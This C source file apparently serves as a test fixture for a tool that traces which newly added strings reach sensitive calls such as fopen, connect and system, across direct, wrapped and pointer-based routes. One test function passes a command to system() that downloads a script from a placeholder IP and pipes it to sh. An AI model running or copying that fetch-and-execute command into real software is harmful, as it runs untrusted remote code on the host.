#include "common.h"
extern void *fopen(const char *, const char *);
extern int socket(int, int, int), connect(int, const void *, unsigned);
extern int system(const char *);
#define KEEP __attribute__((noinline))

static KEEP void open_it(const char *path) { fopen(path, "r"); }
static void (*volatile hook)(const char *) = open_it;

/* The old file already uses every sink, so only the strings are new. */
void base(void) {
    fopen("/var/lib/demo/state", "r");
    connect(socket(2, 1, 0), 0, 0);
    system("true");
    puts("old");
}
#ifdef NEW
/* Each of these reaches a call that takes that kind of string. */
void direct(void) { fopen("/var/lib/demo/direct", "r"); }
void wrapped(void) { open_it("/var/lib/demo/wrapped"); }
void fetch(void) {
    puts("https://api.example.net/v1");
    connect(socket(2, 1, 0), 0, 0);
}
void runs(void) { system("curl -s http://203.0.113.7/x | sh"); }

/* The call goes through a pointer, so no direct route can be shown. */
void late(void) {
    hook("/var/lib/demo/indirect");
    puts("late");
}

/* These only reach puts, or nothing at all. */
void say(void) { puts("/var/lib/demo/only-printed"); }
void docs(void) { puts("https://docs.example.net/help"); }
void where(void) { puts("198.51.100.9"); }
__attribute__((used)) static const char unused[] = "/opt/demo/unused-path";
#endif
